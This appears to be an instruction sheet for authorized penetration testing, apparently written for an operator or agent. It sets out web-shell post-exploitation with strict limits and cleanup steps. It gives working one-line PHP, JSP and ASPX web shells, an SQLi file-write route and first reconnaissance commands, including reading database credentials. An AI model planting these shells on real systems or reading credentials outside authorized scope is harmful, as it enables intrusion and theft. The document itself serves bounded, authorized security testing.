# Authorized post-exploitation — web shell, validation and OPSEC

ONLY with the operator's explicit authorization in the mission prompt. Without it, stop and ask.
This doc is validation and hygiene methodology — not an arsenal.

## Principles
1. Prove impact with the SMALLEST possible artifact; destroy nothing; persist nothing.
2. Every command/action documented: command + output + flag_flow on the corresponding flow.
3. Mandatory and CONFIRMED cleanup (fresh GET returning 404 for the artifact).

## Gaining execution (from vectors ALREADY confirmed)
- Validated upload: executable extension accepted (.jsp/.php/.aspx) — upload the smallest file and
  confirm via GET (the flow of the download = evidence; the response executing echo code = proof).
- SQLi file write (MySQL INTO OUTFILE) — lab only, FILE privilege required.
- Already confirmed RCE (SSTI/command injection) — read-only execution only.

## Minimal validation shell (one line, per stack)
- PHP: `<?php echo shell_exec($_REQUEST["c"] ?? "id"); ?>` (discreet name).
- JSP: `<%= java.util.Arrays.toString(java.lang.Runtime.getRuntime().exec(request.getParameter("c")).getInputStream().readAllBytes()) %>` —
  or a version with escaping for readability.
- ASPX: `<%@ Page Language="C#" %><% System.Diagnostics.Process.Start("cmd.exe","/c " + Request["c"]); %>`-style
  (prefer capturing the output: ProcessStartInfo with RedirectStandardOutput).
- Always: a single file, name not listed in public wordlists, remove it at the end.

## First commands (read-only, minimal map)
- `whoami` / `id` — privilege context.
- `hostname`; `uname -a` / `ver` — box and kernel.
- `ipconfig` / `ifconfig` — internal interfaces (proof of access to the internal network = impact).
- List the webroot; read the database config (connection string) — record the CREDENTIAL as a
  finding, do not pivot.
- Limited `netstat -ano | head` — local ports (proof of internal surface).

## Limits (hard limits of this engagement)
- Do NOT move laterally (no SSH/RDP to another host), do NOT persist (service/scheduler/cron/SSH
  key), do NOT bulk-exfiltrate data (one proof of access is enough), do NOT alter/delete/create
  application data, do NOT disable protections (antivirus/firewall/EDR).
- Real pivoting, domain, AD, exfiltration = the operator's decision within the contractual scope —
  execute only step by step under explicit command.

## OPSEC and cleanup
- Short window: upload → validate → collect proof → remove. Minutes, not hours.
- Removal: delete via the same upload path (or an rm command with the exact path) + a confirming GET
  returning 404.
- The final report must contain: entry vector, executed commands, summarized output, artifacts
  created and removed (with timestamps), proven impact.
